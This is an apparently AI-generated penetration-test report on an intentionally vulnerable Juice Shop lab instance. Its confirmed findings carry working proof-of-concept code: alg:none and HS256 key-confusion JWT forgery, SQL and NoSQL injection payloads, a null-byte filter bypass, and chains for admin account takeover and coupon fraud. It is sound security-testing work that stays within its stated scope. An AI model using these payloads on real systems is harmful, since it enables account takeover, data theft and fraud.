# Task #9 — Report

- **Objective:** identify all security vulnerabilities in the application, strictly within http://juice:3000.
- **Status:** open
- **Planner rounds:** 29
- **Coverage:** 0/26 in-scope assets (0.0%)
- **Findings:** 29 · **Facts:** 27 · **Assets:** 27

## Objectives

- [ ] identify all security vulnerabilities in the application, strictly within http://juice:3000.

## Findings

### #501 — Unsigned (alg:none) JWT lets any anonymous attacker change ANY user's password — full account takeover, including admin

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test whether the account-management endpoints of http://juice:3000 (POST /rest/user/erasure-request, /rest/user/change-password, /rest/user/whoami, /rest/saveLoginIp, PUT /rest/user/:id) derive the acting identity from the UNVERIFIED 'email' claim of a forged alg:none token exactly as POST /rest/user/data-export did (fact 485: id ignored, email claim authoritative) — attempting to erase or overwrite another user's account or change their password purely by forging a victim's email claim, escalating the confirmed cross-user data READ into cross-user account TAKEOVER/DELETION (a broken-authentication mechanism distinct from the id-based DELETE /api/Users in open intent 488 and from the data-export read proof, and from the review/feedback write paths).

http://juice:3000/rest/user/change-password (GET with query params current/new/repeat, as used by the Angular client) derives the acting identity ENTIRELY from the unverified token claims of an unsigned `alg:none` JWT, and validates the "current password" against the token's own `data.password` claim instead of the stored credential.

Flow (v20.3.0, /juice-shop/build/routes/changePassword.js):
1. `data.id` from the JWT selects the target Users row (`{"id":42,email:"a491@test.local"}` changed user 42, not the email-claimed user 41 — id is authoritative here, unlike data-export where email is).
2. The current-password check compares md5(<query `current`>) with the JWT's `data.password` claim, which the attacker supplies. So the attacker never needs the victim's password. A mismatched/absent `password` claim gives 401 "Current password is not correct."; a matching self-chosen claim passes.
3. The handler then `user.update({password: newPassword})` and returns the full user record (including the new md5 hash).

Impact verified end-to-end: password of seeded admin@juice-sh.op (id 1, role admin) was replaced without knowing admin123, the new password logged in successfully as role=admin and read the admin-only full user dump (GET /api/Users, 42 records), then the password was reverted to admin123 (verified: md5('admin123')=0192023a7bbd73250516f069df18b500 and login with admin123 -> 200). The same primitive also changed a second controlled victim account. No Authorization header signature, no csrf token, no ownership check, and no knowledge of the existing password is required; the two-line token can be generated offline and replayed from any client.

Distinct from finding 485 (data-export cross-user READ via email claim) — this is a cross-user WRITE that grants a full authenticated admin session.

**PoC:**

```
# forged unsigned token: id = victim user id, password = md5 of ANY string we choose
python3 - <<'EOF' > forged.tok
import base64,json,hashlib
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h={"typ":"JWT","alg":"none"}
p={"data":{"id":1,"username":"","email":"admin@juice-sh.op",
          "password":hashlib.md5(b"Seed491").hexdigest(),"role":"admin"},"bid":1}
print(b(json.dumps(h).encode())+"."+b(json.dumps(p).encode())+".")
EOF
T=$(cat forged.tok)
# change admin's password without knowing it ('Seed491' is an arbitrary string we chose)
curl -s -i "http://juice:3000/rest/user/change-password?current=Seed491&new=Admin!Temp491&repeat=Admin!Temp491" \
     -H "Authorization: Bearer $T"
# -> HTTP/1.1 200 OK {"user":{"id":1,...,"email":"admin@juice-sh.op","password":"b5e97fe4379f03835dce57a3df0447da","role":"admin",...}}
# log in as the taken-over admin
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
     -d '{"email":"admin@juice-sh.op","password":"Admin!Temp491"}'   # -> 200, role admin
curl -s http://juice:3000/api/Users -H "Authorization: Bearer <admin token from above>"  # -> 200, 42 users
# revert (same primitive, current = the password we just set)
curl -s "http://juice:3000/rest/user/change-password?current=Admin!Temp491&new=admin123&repeat=admin123" \
     -H "Authorization: Bearer <forged token with password=md5('Admin!Temp491')>"   # -> 200
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://juice:3000/rest/user/login \
     -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}'  # -> 200 (reverted)
```

### #493 — Unauthenticated /rest/memories discloses all users' Photo Wall images (imagePath) and email addresses

- **Severity:** high
- **State:** confirmed
- **From intent:** Analyze the ten user-uploaded Photo Wall images that GET http://juice:3000/rest/memories discloses unauthenticated (under /assets/public/images/uploads/: favorite-hiking-place.png, IMG_4253.jpg, BeeHaven.png, the magnet-<ts>.jpg, etc.) for EXIF/GPS metadata and embedded steganography to solve geoStalkingMetaChallenge (id 103, hiking-place GPS), geoStalkingVisualChallenge (id 104, IMG_4253 EXIF) and the hiddenImageChallenge character, and document the unauthenticated exposure of every user's uploaded photos+emails — the actual steg/geo vehicle explicitly flagged in fact 476 that neither the exhausted product-image analysis (454) nor the broad secret sweep (449) examined.

GET http://juice:3000/rest/memories requires no authentication and returns every uploaded Photo Wall photo record, including the stored imagePath under assets/public/images/uploads/ and the owning user's email plus captions, enumerating all users' private uploads. The individual images are then retrievable without auth at /assets/public/images/uploads/<file>. This is the vehicle for geoStalkingMetaChallenge (103), geoStalkingVisualChallenge (104) and hiddenImageChallenge; the per-image EXIF/GPS/steg extraction was not finished in this run (budget), so only the exposure itself is reported as triggered.

**PoC:**

```
curl -s http://juice:3000/rest/memories
# -> 200 OK, JSON array of objects like
#   {"id":N,"caption":"...","imagePath":"assets/public/images/uploads/favorite-hiking-place.png","User":{"email":"<user>@juice-sh.op"}}
# No Authorization header sent. Follow with:
curl -s -o favorite-hiking-place.png http://juice:3000/assets/public/images/uploads/favorite-hiking-place.png
exiftool -a -u -g1 favorite-hiking-place.png   # GPS for challenge 103
curl -s -o IMG_4253.jpg http://juice:3000/assets/public/images/uploads/IMG_4253.jpg
exiftool -a -u -g1 IMG_4253.jpg                # challenge 104
```

### #484 — Missing authorization middleware on PUT /api/Products/:id (and PUT /api/Hints/:id) allows unauthenticated modification of catalog and hint data

- **Severity:** high
- **State:** confirmed
- **From intent:** Systematically map the authorization matrix of http://juice:3000's exposed Sequelize /api/* collections (e.g. Complaints, Feedbacks, Products, Addresses, Cards, Deliveries, Wallets, Recycle, Quantitys, Users) to find additional endpoints that are missing auth middleware, motivated by fact 468 where POST /api/SecurityAnswers executes with NO Authorization header (HTTP 500/201) while its GET returns 401 — testing each collection for unauthenticated GET/POST/PUT/DELETE and verifying the auth-consistency inversion where some write routes accept forged alg:none tokens but reject genuine RS256 tokens, a missing-authorization-middleware class distinct from the endpoint-specific IDOR reads in intents 391/413 and the JWT-forgery findings 407/408.

The Express/Sequelize REST API at http://juice:3000 mounts UPDATE handlers on /api/Products/:id and /api/Hints/:id WITHOUT any authentication/authorization middleware. Whereas the sibling verbs and every other collection return HTTP 401 "No Authorization header was found" when no token is supplied, PUT on these two entities reaches the database handler directly: for a non-existent id it returns the generic JSON 404 {"message":"Not Found","errors":[]}, and for a real id it performs the update anonymously.

Impact: any unauthenticated attacker can rewrite any product's price/description/name (e.g. drop a product to 0.01 to buy it for a cent, or deface the catalog) and can rewrite challenge-hint text shown to all users. POST and DELETE on the same resources are correctly protected, so this is a per-verb authorization gap (missing middleware class), not a role/IDOR issue.

Observation from the same sweep: most other secured /api write routes use a JWT verifier that accepts a forged unsigned alg:none token but rejects a genuine login-issued RS256 token with "error:1E08010C:DECODER routines::unsupported" (documented in the accompanying fact). The PUT /api/Products and PUT /api/Hints gaps need no token at all.

All test mutations were reverted (Product 1 price back to 1.99 / original description; Hint 1 text restored).

**PoC:**

```
# 404 (no auth, handler reached) vs 401 (auth middleware present) proves the gap:
curl -s -o /dev/null -w '%{http_code}\n' -X PUT -H 'Content-Type: application/json' -d '{"id":999999}' http://juice:3000/api/Products/999999
# -> 404  {"message":"Not Found","errors":[]}     (PUT /api/.../Users/999999 on the same server -> 401)

# Unauthenticated price tampering on a real product (NO Authorization header):
curl -s http://juice:3000/api/Products/1 | jq '.data.price'          # 1.99
curl -s -X PUT -H 'Content-Type: application/json' -d '{"price":0.01}' http://juice:3000/api/Products/1
# -> HTTP 200 {"status":"success","data":{"id":1,...,"price":0.01,...}}
curl -s http://juice:3000/api/Products/1 | jq '.data.price'          # 0.01  (persisted)
# revert:
curl -s -X PUT -H 'Content-Type: application/json' -d '{"price":1.99,"description":"The all-time classic."}' http://juice:3000/api/Products/1

# Unauthenticated hint tampering:
curl -s -X PUT -H 'Content-Type: application/json' -d '{"text":"PWNED"}' http://juice:3000/api/Hints/1
# -> HTTP 200 {"status":"success","data":{"id":1,"text":"PWNED",...}}  (reverted to original text afterwards)
```

### #482 — GDPR data export discloses any user's personal data to an unverified (unsigned alg:none) JWT email claim

- **Severity:** high
- **State:** confirmed
- **From intent:** Test the GDPR / personal-data-export flow on http://juice:3000 (the /#/privacy-security/data-export UI backed by a REST endpoint such as POST /rest/user/data-export that returns a download code, then GET /rest/user/data-export/:code) for IDOR — request a data export as one user and then access or enumerate another user's export by manipulating the returned code/identifier or by omitting ownership — to obtain other users' personal data (GDPR data theft), a privacy/access-control surface not covered by intent 413 (track-order/reviews/order-history/complaints) or the basket/product read-IDOR findings.

POST http://juice:3000/rest/user/data-export builds the GDPR export (orders, product reviews, photo-wall memories) from the email claim in the bearer token while performing no ownership check against the token's id and no signature verification worth the name.

Confirmed mechanics:
- The endpoint accepts a fully unsigned {"alg":"none"} token (empty signature). A token with a garbage RS256 signature or an HS256 signature is rejected (401), so only alg:none passes.
- Identity used for lookup is data.email, NOT data.id: token data{id:999,email:"john@juice-sh.op"} returned john@juice-sh.op's own export (id ignored, nonexistent user id accepted); data{id:18,email:"admin@juice-sh.op"} returned admin's 4 orders + 3 reviews; data{id:7,email:"bjoern@owasp.org"} returned bjoern's 3 reviews; data{id:19,email:"emma@juice-sh.op"} returned emma's photo-wall memory (IMG_4253.jpg, "My old workplace...").
- No code/identifier enumeration surface exists: GET /rest/user/data-export, /rest/user/data-export/1, /:abc all return HTTP 500 "Unexpected path"; body fields userId/UserId/id/email are ignored (exports stay scoped to the token email), so the originally hypothesised "download code" IDOR does not exist — the real flaw is the unverified email claim.
- Unauthenticated (no Authorization header) or malformed token => 401 "Something went wrong while submitting CAPTCHA"; note the server also sets a token cookie from the supplied (forged) token in the response, and returns 200 with the exported data for every forged alg:none token.

Impact: any unauthenticated attacker can harvest the private order history, purchased products, review activity and uploaded photo-wall images (with geo/location-implying captions) of every seeded user, including the administrator.

Note: the app's own dataExportChallenge ("GDPR Data Theft", id 39) remained solved=false in GET /api/Challenges (29/116 solved) after this exploitation, so the challenge tracker may key on a different code path (likely a future version's export-code flow); the data exposure above is nevertheless directly reproduced in HTTP responses.

**PoC:**

```
# 1) Forge an unsigned token whose email claim is the victim's (id is irrelevant/ignored)
python3 - <<'EOF'
import base64,json
b=lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).rstrip(b'=').decode()
pl={"data":{"id":999,"email":"admin@juice-sh.op","role":"customer"},"bid":999,"iat":1}
print(f"{b({'typ':'JWT','alg':'none'})}.{b(pl)}.")
EOF
TOK='<output>'
# 2) Pull the victim's GDPR export with no credentials other than the forged token
curl -s -X POST http://juice:3000/rest/user/data-export \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"format":1}'
# -> HTTP 200 userData with admin's 4 orders, 3 reviews
# Same with email=john@juice-sh.op -> mem: http://juice:3000/assets/public/images/uploads/favorite-hiking-place.png ,
# email=emma@juice-sh.op -> mem: .../IMG_4253.jpg "My old workplace..."
# Control: RS256 with garbage signature -> 401; no Authorization header -> 401.
```

### #478 — GDPR "erased" account still authenticates and pre-deletion JWTs remain valid after account deletion (broken account lifecycle / ghost login)

- **Severity:** high
- **State:** confirmed
- **From intent:** Test the erased/deleted-account authentication flaw on http://juice:3000 by attempting to authenticate as or act on behalf of the deleted "Chris" account (ghostLogin challenge in fact 444) — verifying whether account deletion leaves a valid credential/session and whether tokens issued before deletion remain honored, an account-lifecycle broken-authentication mechanism distinct from the SQLi login bypass, alg:none forgery, and PUT /api/Users password-reset takeover already documented.

Account deletion on http://juice:3000 (Juice Shop 20.3.0 build) is a soft delete that leaves the authentication credential and any already-issued session fully usable, so a user who exercised GDPR erasure can still be logged into as a "ghost".

Reproduced against the seeded erased user chris.pike@juice-sh.op (Users.id=14, deletedAt=2026-10-26 16:13:30.185, password hash 10a783b9ed19ea1c67c3a27699f0095b still present; only his SecurityAnswer row was removed — /rest/user/security-question?email=chris.pike@juice-sh.op returns {}). A normal login is refused because Sequelize's paranoid deletedAt predicate excludes the row, but the login query is SQL-injectable, so refusing the erased account is only a filter that can be commented out: "chris.pike@juice-sh.op'--" returns a valid RS256 JWT for id 14 carrying the deletedAt claim and bid 17, and the application's own challenge flag ghostLoginChallenge ("GDPR Data Erasure — Log in with Chris' erased user account") flips to solved. Predicate controls confirm the semantics: "...' AND deletedAt IS NULL--" -> 401 while "...' AND deletedAt IS NOT NULL--" -> 200.

Once authenticated, the erased identity is a fully functional account (read own basket 17, order history, and create/delete basket items). Deletion is also not a session-revocation control: on a controlled account I proved generically that a JWT issued before the account was deleted keeps working afterwards — including write requests — while fresh logins with the same credentials are rejected. The DELETE /api/Users/:id soft-delete itself is reachable with a forged unsigned {"alg":"none"} token (write middleware accepts alg:none and rejects genuine RS256 tokens), so an attacker can trigger the erasure of an account and that account's existing sessions survive it.

Impact: GDPR erasure is ineffective (PII/purchase capability persists), erased accounts remain authenticatable/attackable via the injection path, and no token revocation occurs on account deletion.

**PoC:**

```
1) Erased account state (UNION SQLi, unauthenticated):
curl -s -G http://juice:3000/rest/products/search --data-urlencode "q=banana')) UNION SELECT id,email,1,1,1,1,1,IFNULL(deletedAt,'NULL'),1,1 FROM Users--"
-> {"id":14,"name":"chris.pike@juice-sh.op","createdAt":"2026-10-26 16:13:30.185 +00:00"}  (all other users deletedAt NULL)

2) Honest login refused / injected login accepted:
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"chris.pike@juice-sh.op","password":"whatever455"}'
-> 401 "Invalid email or password."
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d "{\"email\":\"chris.pike@juice-sh.op'--\",\"password\":\"whatever455\"}"
-> 200 {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":17,"umail":"chris.pike@juice-sh.op"}}
   payload: {"data":{"id":14,"email":"chris.pike@juice-sh.op","password":"10a783b9ed19ea1c67c3a27699f0095b","deletedAt":"2026-10-26 16:13:30.185 +00:00"},"bid":17}
Predicate controls: "chris.pike@juice-sh.op' AND deletedAt IS NULL--" -> 401 ; "chris.pike@juice-sh.op' AND deletedAt IS NOT NULL--" -> 200
GET /api/Challenges -> ghostLoginChallenge solved=true (was false; 28 -> 29 solved)

3) Erased identity can transact: with that token GET /rest/basket/17 -> 200 (UserId 14); POST /api/BasketItems {"ProductId":2,"BasketId":17,"quantity":1} -> 200 {"id":39,...}

4) Pre-deletion session survives deletion (controlled account ghost455@test.local, id 35):
- login 16:27:36 UTC -> RS256 token (deletedAt claim null); GET /rest/basket/18 -> 200
- soft-delete: curl -X DELETE http://juice:3000/api/Users/35 -H "Authorization: Bearer <alg:none token>" -> 200 {"status":"success"}; row now deletedAt=2026-10-26 16:27:48.389
- the SAME pre-deletion token afterwards: GET /rest/basket/18 -> 200, GET /rest/order-history -> 200, POST /api/BasketItems {"ProductId":1,"BasketId":18,"quantity":1} -> 200 {"id":38,...}
- fresh login ghost455@test.local/Ghost455!Pass after deletion -> 401 "Invalid email or password."
```

### #472 — Unauthenticated/forgeable write to /api/SecurityAnswers enables full account takeover of seeded users (admin@juice-sh.op) via the password-reset chain

- **Severity:** critical
- **State:** confirmed
- **From intent:** Exploit the unauthenticated WRITE primitive at POST http://juice:3000/api/SecurityAnswers (fact 457: unprivileged users can create/overwrite a user's SecurityQuestionId/answer row) to overwrite a victim's stored security answer with a known value, then call POST http://juice:3000/rest/user/reset-password with that known answer (proven end-to-end in fact 457 to reset the password and return the user) and log in via POST http://juice:3000/rest/user/login — achieving account takeover of a seeded user (e.g. admin@juice-sh.op) purely through the write+reset chain, a mechanism distinct from the read-only exposure in 441, the MD5/SHA crack paths in 448/441, the online brute-force in 411, and the PUT /api/Users path in finding 434.

The security-question write API is not properly authorized, which converts the password-reset flow into an unauthenticated account-takeover chain.

Two weak write paths exist on http://juice:3000:
1. POST /api/SecurityAnswers has NO authentication middleware — a request with no Authorization header reaches the data layer (a valid UserId creates a row, HTTP 201; a non-existent UserId returns HTTP 500 "SQLITE_CONSTRAINT: FOREIGN KEY constraint failed" instead of 401), while GET on the same collection correctly returns 401. This lets anyone plant a known security answer for any user who does not yet have one.
2. PUT /api/SecurityAnswers/:id requires a token but accepts unsigned/forged tokens: an {"alg":"none"} JWT with role customer is accepted (HTTP 200), while a genuine RS256 token from a real login is rejected (401 "DECODER routines::unsupported"). This allows overwriting an existing user's security question/answer.

Once the stored answer is known, POST /rest/user/reset-password compares it against the stored transform and, on match, sets a new password for that user — yielding full authentication bypass.

Reproduced against the seeded admin account admin@juice-sh.op: overwrote answer row id=1 (UserId 1) with "Takeover460!", reset the password to Pwned460!Pass (HTTP 200 returning the admin user object), logged in and received an RS256 JWT with data.id=1/data.role=admin, and used that token to read the admin-only GET /api/Users (31 records). Controlling for question-guessing: the reset returns HTTP 401 "Wrong answer to security question." for wrong answers, including the original stored hash, so the overwrite is the operative step. Environment was restored afterwards (admin password reset back to admin123 via the same chain; admin's answer row now holds the hash of "Takeover460!" and cannot be restored because answers are hashed on write).

**PoC:**

```
# 1) forge an unsigned token (no credentials)
TOK='eyJ0eXAiOiAiSldUIiwgImFsZyI6ICJub25lIn0.eyJkYXRhIjogeyJpZCI6IDIsICJlbWFpbCI6ICJlQHgiLCAicm9sZSI6ICJjdXN0b21lciIsICJpc0FjdGl2ZSI6IHRydWV9LCAiYmlkIjogMiwgImlhdCI6IDE3OTMwMzIwMDB9.'

# 2) overwrite the victim's (admin, UserId 1) security answer with a known value
curl -X PUT http://juice:3000/api/SecurityAnswers/1 -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"UserId":1,"SecurityQuestionId":2,"answer":"Takeover460!"}'
# => 200 {"UserId":1,"SecurityQuestionId":2,"id":1,"answer":"cb7477ee2011908890f0e323484dd9934fa97081f4a683b053d9ff795e9a8fd1",...}

# 3) reset the password using the answer we just planted
curl -X POST http://juice:3000/rest/user/reset-password -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","answer":"Takeover460!","new":"Pwned460!Pass","repeat":"Pwned460!Pass"}'
# => 200 {"user":{"id":1,"email":"admin@juice-sh.op","role":"admin","password":"6c1f135babce598b7656103c13f3923a",...}}

# 4) log in as admin and use the admin-only API
curl -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"Pwned460!Pass"}'   # => 200, JWT with role admin
curl http://juice:3000/api/Users -H "Authorization: Bearer <that JWT>"   # => 200, 31 users

# Tokenless variant (create answer for a user without one):
curl -X POST http://juice:3000/api/SecurityAnswers -H 'Content-Type: application/json' \
  -d '{"UserId":34,"SecurityQuestionId":2,"answer":"SelfOwn460!","id":1004}'   # => 201, no auth header
# then reset-password with answer SelfOwn460! => 200 and login with new password => 200

# Control: wrong answer (and the original stored hash) => 401 "Wrong answer to security question."
```

### #467 — NoSQL operator injection in PATCH /rest/products/reviews allows any customer to mass-modify other users' product reviews

- **Severity:** high
- **State:** confirmed
- **From intent:** Test a NoSQL-operator injection class on http://juice:3000's product-review update endpoints (PUT /rest/products/:id/reviews and /api/Reviews/:id) by submitting query/body values such as {"id":{"$ne":-1}} or {"$gt":""} in the review id/author fields to see whether operators are interpreted, aiming to update or affect multiple reviews at once without ownership — the still-unsolved noSqlReviews challenge from the /api/Challenges catalog (fact 444), a database-injection mechanism distinct from the already-confirmed SQL injection and not covered by any open or running intent.

http://juice:3000 passes the JSON body field `id` of PATCH /rest/products/reviews directly into a MarsDB (Mongo-style) update query without validating its type. Supplying a query operator object instead of a plain id string turns the update into a mass update over every matching review, and no ownership/role check is applied — any authenticated account (even a freshly self-registered role=customer user) can rewrite reviews authored by other users, including admin. An admin token with {"id":{"$ne":-1}} rewrote all 30 reviews of 12 different authors in one request. The application's own catalog marks this as the "NoSQL Manipulation — update multiple product reviews at the same time" (noSqlReviewsChallenge) challenge, which flipped to solved=true. Impact: mass integrity/manipulation of user-generated content and a database-query injection primitive (arbitrary operator evaluation confirmed with $in, $ne and $regex).

**PoC:**

```
# any authenticated user works; low-priv example: self-registered role=customer account
curl -s -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' \
  -d '{"email":"review453@test.local","password":"Passw0rd!453","passwordRepeat":"Passw0rd!453","securityQuestion":{"id":1},"securityAnswer":"x"}'
TOK=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"review453@test.local","password":"Passw0rd!453"}' | jq -r .authentication.token)

# 1) modify two reviews owned by OTHER users (admin@juice-sh.op and basil@juice-sh.op)
curl -s -X PATCH http://juice:3000/rest/products/reviews -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"id":{"$in":["AH4iDPRefzxognSJc","dAtTfqiF7DoPLAzYa"]},"message":"pwned"}'
# -> HTTP 200 {"modified":2,...,"updated":[{"author":"admin@juice-sh.op","message":"pwned"},{"author":"basil@juice-sh.op","message":"pwned"}]}

# 2) mass-update ALL reviews (30 rows, 12 authors) in one request
curl -s -X PATCH http://juice:3000/rest/products/reviews -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{"id":{"$ne":-1},"message":"pwned all"}'
# -> HTTP 200 {"modified":30,...}

# verification
curl -s http://juice:3000/rest/products/1/reviews   # shows "pwned" for reviews of other authors
curl -s http://juice:3000/api/Challenges | jq '.data[]|select(.key=="noSqlReviewsChallenge")|.solved'  # true
```

### #463 — Expired campaign coupons can be redeemed indefinitely by forging the client-side couponData date (Expired Coupon / manipulateClockChallenge)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Exploit the client-side coupon logic on http://juice:3000 (the Angular main.js campaigns table with validOn timestamps and discount percentages) to prove the "Forged Coupon" (craft a coupon giving >=80% discount) and "Expired Coupon" (manipulate the client clock/validOn date to redeem an otherwise-expired high-value coupon at PUT /rest/basket/:id/coupon) vulnerabilities — a distinct client-side validation mechanism not covered by the exhausted server-side coupon testing (fact 428) which only proved server-side code redemption inert.

The Angular payment component on http://juice:3000 validates campaign coupons purely client-side against a hard-coded table (WMNSDY2019 75%, WMNSDY2020/2021/2022/2023 60%, ORANGE2020 50%, ORANGE2021/2022/2023 40%) using a day-granular `validOn` epoch derived from the user's own clock (`new Date()` with a `getTimezoneOffset()` adjustment). The checkout request then sends that user-controlled pair as `couponData: btoa("<CODE>-<validOn-epoch-ms>")` to POST /rest/basket/:id/checkout. The server accepts the client-supplied timestamp verbatim and applies the campaign's percentage from its own table, so a coupon that expired years ago can be redeemed at any time simply by encoding its original validOn date instead of today's - no clock manipulation even required. This was reproduced end-to-end: a 1.99 Apple Juice order came out at 0.50 with promotionalAmount 1.49 (WMNSDY2019, expired 2019-03-08), 0.80 (WMNSDY2020, expired 2020-03-08) and 1.19 (ORANGE2023, expired 2023-05-04). The corresponding application challenge flipped to solved. The companion "Forged Coupon" (>=80% discount) challenge could NOT be forged: every attempt to supply an arbitrary discount value in couponData (JSON objects with discount:99, "<code>-80", "80-<code>-<ts>") resulted in promotionalAmount 0, showing the discount percentage itself is server-side.

**PoC:**

```
# 1. Register/login any customer, add a product, create an address + card
TOKEN=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"coupon430@test.local","password":"Passw0rd!430"}' | jq -r .authentication.token)
BID=13
# 2. The UI would send btoa("<CODE>-<TODAY_AT_MIDNIGHT_EPOCH>"); instead send the EXPIRED campaign's validOn epoch (2019-03-08):
COUPON=$(printf 'WMNSDY2019-1551999600000' | base64 -w0)   # -> V01OU0RZMjAxOS0xNTUxOTk5NjAwMDAw
curl -s -X POST http://juice:3000/rest/basket/$BID/checkout -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"couponData\":\"$COUPON\",\"orderDetails\":{\"paymentId\":\"9\",\"addressId\":7,\"deliveryMethodId\":3}}"
# -> HTTP 200 {"orderConfirmation":"3f13-3b382d11e0092e38"}
curl -s http://juice:3000/rest/order-history -H "Authorization: Bearer $TOKEN" | jq '.data[0]|{orderId,promotionalAmount,totalPrice}'
# -> {"orderId":"3f13-3b382d11e0092e38","promotionalAmount":"1.49","totalPrice":0.5}   (75% off a 1.99 item, years after expiry)
# Control: same code without the expired date -> {"promotionalAmount":"0","totalPrice":1.99}
# /api/Challenges -> manipulateClockChallenge ("Expired Coupon") solved=true
```

### #461 — Vulnerable & outdated components (A06): exposed dependency manifest/lockfile with CVE-bearing versions and live RS256→HS256 key-confusion JWT forgery via /encryptionkeys/jwt.pub

- **Severity:** high
- **State:** confirmed
- **From intent:** Identify known-vulnerable / outdated components at http://juice:3000 (OWASP A06) by using the leaked /ftp/package.json.bak and the 750 KB package-lock.json.bak (both fetched via the confirmed %2500.md filter bypass) to pin the component versions — express-jwt 0.1.3, jsonwebtoken ~8, sanitize-html 1.4.2, libxmljs ~0.18, multer ~1.3, js-yaml 3.10, marsdb, sequelize ~4 — and map each to its published CVE, then verify whether the running build (version 20.3.0) is exploitable through that dependency (e.g. sanitize-html mXSS bypass, js-yaml/deserialization, jsonwebtoken key-confusion), reporting a distinct 'vulnerable and outdated components' class that no XSS/CSRF/SSRF/crypto/B2B intent currently examines.

Two-part A06 issue on http://juice:3000.

(a) Component inventory disclosure: the app ships its own npm artefacts in the public /ftp directory and the null-byte filter bypass (%2500.md) makes them downloadable without authentication. GET /ftp/package.json.bak%2500.md (4263 B) returns juice-shop 6.2.0-SNAPSHOT with dependencies pinned to ancient major versions (express-jwt 0.1.3, jsonwebtoken ~8, sanitize-html 1.4.2, libxmljs ~0.18, multer ~1.3, js-yaml 3.10, marsdb ~0.6, sequelize ~4, express ~4.16, request ~2, glob ~5.0, grunt ~1.0, engines node >=6 <=9), and GET /ftp/package-lock.json.bak%2500.md (750353 B, lockfileVersion 3) resolves 1968 exact versions incl. jsonwebtoken 8.5.1, express-jwt 0.1.3, sanitize-html 1.4.2, libxmljs 0.18.8, multer 1.3.1, js-yaml 3.10.0, sequelize 4.44.4, express 4.16.4, path-to-regexp 0.1.7, qs 6.5.2, json5 0.4.0, tar 2.2.2. Published advisories for those pinned versions (lookup only): jsonwebtoken 8.5.1 → CVE-2022-23539 (RSA public key usable as HMAC secret) / CVE-2022-23540 / CVE-2022-23541 / CVE-2022-23529, all fixed in 9.0.0; express-jwt 0.1.3 → CVE-2020-15084 class (algorithm list not enforced, fixed 6.0.0); path-to-regexp 0.1.7 → CVE-2024-45296; qs 6.5.2 → CVE-2022-24999; json5 0.4.0 → CVE-2022-46175; tar 2.2.2 → CVE-2018-20834/CVE-2021-32803/32804; express 4.16.4 → CVE-2024-29041; sanitize-html 1.4.2 → pre-2.x sanitizer-bypass family; js-yaml 3.10.0 → CVE-2019-1010266 class unsafe load; libxmljs 0.18.8 → XXE/entity-expansion advisories; marsdb 0.6.11 → no CVE, abandoned package. The running build self-reports 20.3.0 via unauthenticated /rest/admin/application-version, so the leaked manifest corresponds to an older release line, but it is still served by this instance.

(b) The pinned JWT stack is exploitable, not just outdated: /encryptionkeys/jwt.pub returns the 248-byte RSA public key unauthenticated, the app signs logins with RS256, and yet the read middleware accepts HS256/HS384/HS512 tokens whose HMAC key is that public key. A forged token yields full admin impersonation on read APIs. Negative controls (no header, garbage token, wrong HMAC secret) are all rejected with 401, so the acceptance is specific to the key-confusion primitive and not a blanket auth bypass: this is exactly the CVE-2022-23539/23540 jsonwebtoken <9 behaviour left unpinned by express-jwt 0.1.3. The application's own challenge engine confirms it: forging a token for rsa_lord@juice-sh.op flipped "Forged Signed JWT" (jwtForgedChallenge) from solved=false to solved=true (total 25→26). Higher-impact chains (e.g. forging deluxe/role claims for arbitrary seeded users, intent 426) follow from the same primitive. Note the sibling write-middleware group (/api/Users PUT, /api/SecurityAnswers) rejects the HS256-with-pubkey token but still accepts unsigned alg:none tokens (fact 433), so the alg:none bypass is separate and already filed; this finding is the component-version-correlated key-confusion path.

Not triggered in this build (kept as inferred mappings only): sanitize-html 1.4.2 mXSS, js-yaml 3.10 !!js/* code execution, libxmljs 0.18 XXE and multer 1.3.1 limit bypass — /file-upload rejects .yaml/.xml filenames with 410 and XML bodies are not parsed, and the yamlBomb/xxe/fileWrite challenges are Docker-disabled (facts 427/443/444).

**PoC:**

```
# 1) unauthenticated download of the outdated dependency inventory (null-byte filter bypass)
curl -s -o package.json.bak      'http://juice:3000/ftp/package.json.bak%2500.md'        # 200, 4263 B, juice-shop 6.2.0-SNAPSHOT, jsonwebtoken ~8, express-jwt 0.1.3, sanitize-html 1.4.2, js-yaml 3.10, libxmljs ~0.18, multer ~1.3, marsdb ~0.6, sequelize ~4
curl -s -o package-lock.json.bak 'http://juice:3000/ftp/package-lock.json.bak%2500.md'   # 200, 750353 B, 1968 packages: jsonwebtoken 8.5.1, express-jwt 0.1.3, sanitize-html 1.4.2, js-yaml 3.10.0, tar 2.2.2, path-to-regexp 0.1.7, qs 6.5.2
curl -s http://juice:3000/rest/admin/application-version                                 # {"version":"20.3.0"}
curl -s http://juice:3000/ftp/package.json.bak                                           # 403 "Only .md and .pdf files are allowed!"
curl -s -o jwt.pub http://juice:3000/encryptionkeys/jwt.pub                              # 200, 248 B RSA PUBLIC KEY

# 2) RS256 -> HS256 key confusion: HMAC-sign a forged admin token with the public key as secret
python3 - <<'PY' > forged.txt
import base64,hmac,hashlib,json,time
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h=b(json.dumps({'typ':'JWT','alg':'HS256'},separators=(',',':')).encode())
